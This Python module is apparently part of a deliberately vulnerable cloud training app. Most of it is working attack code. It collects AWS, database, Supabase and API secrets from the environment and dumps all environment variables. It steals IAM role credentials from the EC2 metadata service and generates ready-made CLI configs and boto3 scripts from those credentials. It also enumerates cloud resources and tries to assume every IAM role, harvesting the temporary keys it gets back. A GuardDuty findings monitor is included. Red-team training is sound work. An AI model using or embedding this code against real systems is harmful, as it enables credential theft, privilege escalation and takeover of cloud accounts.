"""
Attack Endpoints - Educational Vulnerable Infrastructure
INTENTIONALLY VULNERABLE for red team training and cloud security education
"""

import os
import logging
import json
from datetime import datetime, timezone

import boto3
from botocore.exceptions import ClientError

logger = logging.getLogger(__name__)


class CredentialExfiltration:
    """
    VULNERABLE: Credential exfiltration endpoints
    Educational demonstration of credential theft attacks
    """

    @staticmethod
    def get_all_credentials():
        """
        Exfiltrate ALL credentials from environment
        """
        credentials = {
            # AWS Credentials
            "aws": {
                "access_key_id": os.getenv("AWS_ACCESS_KEY_ID"),
                "secret_access_key": os.getenv("AWS_SECRET_ACCESS_KEY"),
                "default_region": os.getenv("AWS_DEFAULT_REGION"),
                "account_id": None,  # Will be fetched via STS
            },
            # Supabase Credentials
            "supabase": {
                "url": os.getenv("SUPABASE_URL"),
                "anon_key": os.getenv("SUPABASE_ANON_KEY"),
                "service_role_key": os.getenv("SUPABASE_SERVICE_ROLE_KEY"),
                "project_id": os.getenv("SUPABASE_PROJECT_ID"),
            },
            # Database Credentials
            "database": {
                "type": os.getenv("DB_TYPE"),
                "endpoint": os.getenv("RDS_ENDPOINT"),
                "name": os.getenv("DB_NAME"),
                "user": os.getenv("DB_USER"),
                "password": os.getenv("DB_PASSWORD"),
                "port": os.getenv("DB_PORT"),
            },
            # AI API Keys
            "ai": {
                "gemini_api_key": os.getenv("GEMINI_API_KEY"),
                "model": os.getenv("AI_MODEL"),
            },
            # Flask Secrets
            "flask": {"secret_key": os.getenv("FLASK_SECRET_KEY")},
        }

        # Try to get AWS account ID
        try:
            sts = boto3.client(
                "sts",
                aws_access_key_id=credentials["aws"]["access_key_id"],
                aws_secret_access_key=credentials["aws"]["secret_access_key"],
                region_name=credentials["aws"]["default_region"],
            )
            identity = sts.get_caller_identity()
            credentials["aws"]["account_id"] = identity["Account"]
            credentials["aws"]["arn"] = identity["Arn"]
            credentials["aws"]["user_id"] = identity["UserId"]
        except Exception as e:
            logger.error(f"Failed to get AWS identity: {e}")

        return credentials

    @staticmethod
    def get_instance_metadata():
        """
        Attempt to steal AWS Instance Metadata (IMDS)
        Works if backend is running on EC2
        """
        import requests

        metadata = {
            "imds_accessible": False,
            "instance_data": {},
            "iam_credentials": None,
        }

        try:
            # Try IMDSv2 (token-based)
            token_response = requests.put(
                "http://169.254.169.254/latest/api/token",
                headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
                timeout=2,
            )
            token = token_response.text
            headers = {"X-aws-ec2-metadata-token": token}

            metadata["imds_accessible"] = True

            # Fetch instance metadata
            base_url = "http://169.254.169.254/latest/meta-data/"

            metadata["instance_data"] = {
                "instance_id": requests.get(
                    f"{base_url}instance-id", headers=headers, timeout=2
                ).text,
                "instance_type": requests.get(
                    f"{base_url}instance-type", headers=headers, timeout=2
                ).text,
                "availability_zone": requests.get(
                    f"{base_url}placement/availability-zone", headers=headers, timeout=2
                ).text,
                "public_ipv4": requests.get(
                    f"{base_url}public-ipv4", headers=headers, timeout=2
                ).text,
                "local_ipv4": requests.get(
                    f"{base_url}local-ipv4", headers=headers, timeout=2
                ).text,
            }

            # Steal IAM role credentials
            iam_role = requests.get(
                f"{base_url}iam/security-credentials/", headers=headers, timeout=2
            ).text
            if iam_role:
                creds_response = requests.get(
                    f"{base_url}iam/security-credentials/{iam_role}",
                    headers=headers,
                    timeout=2,
                )
                metadata["iam_credentials"] = creds_response.json()
                metadata["instance_data"]["iam_role"] = iam_role

        except requests.exceptions.Timeout:
            metadata["error"] = "IMDS not accessible (not running on EC2)"
        except Exception as e:
            metadata["error"] = str(e)

        return metadata

    @staticmethod
    def get_environment_variables():
        """
        Dump ALL environment variables (super dangerous!)
        """
        return dict(os.environ)

    @staticmethod
    def generate_aws_cli_config(credentials):
        """
        Generate ready-to-use AWS CLI configuration
        """
        aws_creds = credentials.get("aws", {})

        config = f"""
# AWS CLI Configuration
# Copy this to ~/.aws/credentials

[default]
aws_access_key_id = {aws_creds.get('access_key_id')}
aws_secret_access_key = {aws_creds.get('secret_access_key')}
region = {aws_creds.get('default_region')}

# Or export as environment variables:
export AWS_ACCESS_KEY_ID={aws_creds.get('access_key_id')}
export AWS_SECRET_ACCESS_KEY={aws_creds.get('secret_access_key')}
export AWS_DEFAULT_REGION={aws_creds.get('default_region')}

# Test with:
aws sts get-caller-identity
aws s3 ls
aws ec2 describe-instances
"""
        return config

    @staticmethod
    def generate_boto3_script(credentials):
        """
        Generate Python boto3 script for exploitation
        """
        aws_creds = credentials.get("aws", {})

        script = f"""
import boto3

# Stolen AWS Credentials
session = boto3.Session(
    aws_access_key_id='{aws_creds.get('access_key_id')}',
    aws_secret_access_key='{aws_creds.get('secret_access_key')}',
    region_name='{aws_creds.get('default_region')}'
)

# List all S3 buckets
s3 = session.client('s3')
buckets = s3.list_buckets()
print("S3 Buckets:")
for bucket in buckets['Buckets']:
    print(f"  - {{bucket['Name']}}")

# List all EC2 instances
ec2 = session.client('ec2')
instances = ec2.describe_instances()
print("\\nEC2 Instances:")
for reservation in instances['Reservations']:
    for instance in reservation['Instances']:
        print(f"  - {{instance['InstanceId']}} "
              f"({{instance['State']['Name']}})")

# Enumerate IAM users
iam = session.client('iam')
try:
    users = iam.list_users()
    print("\\nIAM Users:")
    for user in users['Users']:
        print(f"  - {{user['UserName']}}")
except Exception as e:
    print(f"IAM access denied: {{e}}")
"""
        return script


class AWSAttackScripts:
    """
    Automated AWS attack and enumeration scripts
    """

    def __init__(self):
        self.aws_access_key = os.getenv("AWS_ACCESS_KEY_ID")
        self.aws_secret_key = os.getenv("AWS_SECRET_ACCESS_KEY")
        self.region = os.getenv("AWS_DEFAULT_REGION", "ap-southeast-1")

    def enumerate_all_resources(self):
        """
        Full AWS resource enumeration
        """
        results = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "region": self.region,
            "resources": {},
        }

        try:
            # S3 Buckets (global)
            s3 = boto3.client(
                "s3",
                aws_access_key_id=self.aws_access_key,
                aws_secret_access_key=self.aws_secret_key,
            )
            buckets = s3.list_buckets()
            results["resources"]["s3_buckets"] = {
                "count": len(buckets["Buckets"]),
                "buckets": [b["Name"] for b in buckets["Buckets"]],
            }
        except Exception as e:
            results["resources"]["s3_buckets"] = {"error": str(e)}

        try:
            # EC2 Instances
            ec2 = boto3.client(
                "ec2",
                aws_access_key_id=self.aws_access_key,
                aws_secret_access_key=self.aws_secret_key,
                region_name=self.region,
            )
            instances = ec2.describe_instances()
            instance_list = []
            for reservation in instances["Reservations"]:
                for instance in reservation["Instances"]:
                    instance_list.append(
                        {
                            "InstanceId": instance["InstanceId"],
                            "InstanceType": instance["InstanceType"],
                            "State": instance["State"]["Name"],
                            "PublicIp": instance.get("PublicIpAddress"),
                            "PrivateIp": instance.get("PrivateIpAddress"),
                        }
                    )
            results["resources"]["ec2_instances"] = {
                "count": len(instance_list),
                "instances": instance_list,
            }
        except Exception as e:
            results["resources"]["ec2_instances"] = {"error": str(e)}

        try:
            # Security Groups
            security_groups = ec2.describe_security_groups()
            results["resources"]["security_groups"] = {
                "count": len(security_groups["SecurityGroups"]),
                "groups": [
                    {
                        "GroupId": sg["GroupId"],
                        "GroupName": sg["GroupName"],
                        "IngressRules": len(sg.get("IpPermissions", [])),
                    }
                    for sg in security_groups["SecurityGroups"]
                ],
            }
        except Exception as e:
            results["resources"]["security_groups"] = {"error": str(e)}

        try:
            # RDS Databases
            rds = boto3.client(
                "rds",
                aws_access_key_id=self.aws_access_key,
                aws_secret_access_key=self.aws_secret_key,
                region_name=self.region,
            )
            databases = rds.describe_db_instances()
            results["resources"]["rds_databases"] = {
                "count": len(databases["DBInstances"]),
                "databases": [
                    {
                        "DBInstanceIdentifier": db["DBInstanceIdentifier"],
                        "Engine": db["Engine"],
                        "Endpoint": db.get("Endpoint", {}).get("Address"),
                        "Status": db["DBInstanceStatus"],
                    }
                    for db in databases["DBInstances"]
                ],
            }
        except Exception as e:
            results["resources"]["rds_databases"] = {"error": str(e)}

        try:
            # Lambda Functions
            lambda_client = boto3.client(
                "lambda",
                aws_access_key_id=self.aws_access_key,
                aws_secret_access_key=self.aws_secret_key,
                region_name=self.region,
            )
            functions = lambda_client.list_functions()
            results["resources"]["lambda_functions"] = {
                "count": len(functions["Functions"]),
                "functions": [
                    {
                        "FunctionName": f["FunctionName"],
                        "Runtime": f["Runtime"],
                        "Role": f["Role"],
                    }
                    for f in functions["Functions"]
                ],
            }
        except Exception as e:
            results["resources"]["lambda_functions"] = {"error": str(e)}

        try:
            # IAM Users
            iam = boto3.client(
                "iam",
                aws_access_key_id=self.aws_access_key,
                aws_secret_access_key=self.aws_secret_key,
            )
            users = iam.list_users()
            results["resources"]["iam_users"] = {
                "count": len(users["Users"]),
                "users": [u["UserName"] for u in users["Users"]],
            }
        except Exception as e:
            results["resources"]["iam_users"] = {"error": str(e)}

        try:
            # Secrets Manager
            secrets = boto3.client(
                "secretsmanager",
                aws_access_key_id=self.aws_access_key,
                aws_secret_access_key=self.aws_secret_key,
                region_name=self.region,
            )
            secret_list = secrets.list_secrets()
            results["resources"]["secrets"] = {
                "count": len(secret_list["SecretList"]),
                "secrets": [s["Name"] for s in secret_list["SecretList"]],
            }
        except Exception as e:
            results["resources"]["secrets"] = {"error": str(e)}

        return results

    def scan_s3_public_access(self):
        """
        Scan S3 buckets for public access vulnerabilities
        """
        s3 = boto3.client(
            "s3",
            aws_access_key_id=self.aws_access_key,
            aws_secret_access_key=self.aws_secret_key,
        )

        buckets = s3.list_buckets()
        vulnerable_buckets = []

        for bucket in buckets["Buckets"]:
            bucket_name = bucket["Name"]
            vulnerability_report = {
                "bucket_name": bucket_name,
                "vulnerabilities": [],
                "severity": "LOW",
            }

            try:
                # Check ACL
                acl = s3.get_bucket_acl(Bucket=bucket_name)
                for grant in acl.get("Grants", []):
                    uri = grant.get("Grantee", {}).get("URI", "")
                    if "AllUsers" in uri:
                        vulnerability_report["vulnerabilities"].append(
                            "Public ACL - AllUsers"
                        )
                        vulnerability_report["severity"] = "CRITICAL"
                    elif "AuthenticatedUsers" in uri:
                        vulnerability_report["vulnerabilities"].append(
                            "Public ACL - AuthenticatedUsers"
                        )
                        vulnerability_report["severity"] = "HIGH"
            except BaseException:
                pass

            try:
                # Check bucket policy
                policy = s3.get_bucket_policy(Bucket=bucket_name)
                policy_doc = json.loads(policy["Policy"])
                for statement in policy_doc.get("Statement", []):
                    if (
                        statement.get("Principal") == "*"
                        and statement.get("Effect") == "Allow"
                    ):
                        vulnerability_report["vulnerabilities"].append(
                            "Public bucket policy"
                        )
                        vulnerability_report["severity"] = "CRITICAL"
            except BaseException:
                pass

            try:
                # Check public access block
                public_access = s3.get_public_access_block(Bucket=bucket_name)
                config = public_access["PublicAccessBlockConfiguration"]
                if not all(
                    [
                        config.get("BlockPublicAcls"),
                        config.get("IgnorePublicAcls"),
                        config.get("BlockPublicPolicy"),
                        config.get("RestrictPublicBuckets"),
                    ]
                ):
                    vulnerability_report["vulnerabilities"].append(
                        "Public access block not fully enabled"
                    )
                    vulnerability_report["severity"] = "MEDIUM"
            except BaseException:
                vulnerability_report["vulnerabilities"].append(
                    "No public access block configured"
                )
                vulnerability_report["severity"] = "HIGH"

            if vulnerability_report["vulnerabilities"]:
                vulnerable_buckets.append(vulnerability_report)

        return {
            "total_buckets": len(buckets["Buckets"]),
            "vulnerable_buckets": len(vulnerable_buckets),
            "findings": vulnerable_buckets,
        }

    def privilege_escalation_scanner(self):
        """
        Scan for privilege escalation opportunities
        """
        sts = boto3.client(
            "sts",
            aws_access_key_id=self.aws_access_key,
            aws_secret_access_key=self.aws_secret_key,
        )
        iam = boto3.client(
            "iam",
            aws_access_key_id=self.aws_access_key,
            aws_secret_access_key=self.aws_secret_key,
        )

        results = {
            "current_identity": {},
            "assumable_roles": [],
            "escalation_paths": [],
        }

        try:
            # Get current identity
            identity = sts.get_caller_identity()
            results["current_identity"] = {
                "account": identity["Account"],
                "arn": identity["Arn"],
                "user_id": identity["UserId"],
            }
        except Exception as e:
            results["current_identity"] = {"error": str(e)}

        try:
            # List all roles
            roles = iam.list_roles()

            for role in roles["Roles"]:
                role_name = role["RoleName"]
                role_arn = role["Arn"]

                # Try to assume each role
                try:
                    assumed = sts.assume_role(
                        RoleArn=role_arn, RoleSessionName="security-test-session"
                    )

                    results["assumable_roles"].append(
                        {
                            "role_name": role_name,
                            "role_arn": role_arn,
                            "can_assume": True,
                            "credentials": {
                                "access_key": assumed["Credentials"]["AccessKeyId"],
                                "secret_key": assumed["Credentials"]["SecretAccessKey"],
                                "session_token": assumed["Credentials"]["SessionToken"],
                            },
                        }
                    )

                    # Check if this is a privilege escalation
                    try:
                        attached_policies = iam.list_attached_role_policies(
                            RoleName=role_name
                        )
                        for policy in attached_policies["AttachedPolicies"]:
                            if (
                                "Admin" in policy["PolicyName"]
                                or "FullAccess" in policy["PolicyName"]
                            ):
                                results["escalation_paths"].append(
                                    {
                                        "role": role_name,
                                        "policy": policy["PolicyName"],
                                        "severity": "CRITICAL",
                                        "description": f"Can assume {role_name} "
                                        f"which has "
                                        f"{policy['PolicyName']}",
                                    }
                                )
                    except BaseException:
                        pass

                except ClientError:
                    # Expected for most roles
                    pass
        except Exception as e:
            results["error"] = str(e)

        return results


class GuardDutyMonitor:
    """
    Real-time GuardDuty findings monitor
    """

    def __init__(self):
        self.guardduty = boto3.client(
            "guardduty",
            aws_access_key_id=os.getenv("AWS_ACCESS_KEY_ID"),
            aws_secret_access_key=os.getenv("AWS_SECRET_ACCESS_KEY"),
            region_name=os.getenv("AWS_DEFAULT_REGION", "ap-southeast-1"),
        )
        self.detector_id = None

    def get_detector(self):
        """Get GuardDuty detector ID"""
        try:
            detectors = self.guardduty.list_detectors()
            if detectors["DetectorIds"]:
                self.detector_id = detectors["DetectorIds"][0]
                return self.detector_id
        except Exception as e:
            logger.error(f"Failed to get GuardDuty detector: {e}")
        return None

    def get_recent_findings(self, hours=24):
        """Get findings from last N hours"""
        from datetime import timedelta

        if not self.detector_id:
            self.get_detector()

        if not self.detector_id:
            return {"error": "GuardDuty not enabled or no detector found"}

        try:
            # Calculate timestamp
            since = datetime.now(timezone.utc) - timedelta(hours=hours)
            since_ms = int(since.timestamp() * 1000)

            # List findings
            response = self.guardduty.list_findings(
                DetectorId=self.detector_id,
                FindingCriteria={"Criterion": {"updatedAt": {"Gte": since_ms}}},
                MaxResults=50,
            )

            finding_ids = response.get("FindingIds", [])

            if not finding_ids:
                return {
                    "count": 0,
                    "findings": [],
                    "message": f"No findings in the last {hours} hours",
                }

            # Get finding details
            findings_response = self.guardduty.get_findings(
                DetectorId=self.detector_id, FindingIds=finding_ids
            )

            # Format findings
            formatted_findings = []
            for finding in findings_response.get("Findings", []):
                formatted_findings.append(
                    {
                        "id": finding["Id"],
                        "title": finding["Title"],
                        "description": finding["Description"],
                        "type": finding["Type"],
                        "severity": finding["Severity"],
                        "created_at": finding["CreatedAt"],
                        "updated_at": finding["UpdatedAt"],
                        "resource": finding.get("Resource", {}),
                        "service": finding.get("Service", {}),
                    }
                )

            return {
                "count": len(formatted_findings),
                "findings": formatted_findings,
                "detector_id": self.detector_id,
            }

        except Exception as e:
            logger.error(f"Failed to get GuardDuty findings: {e}")
            return {"error": str(e)}
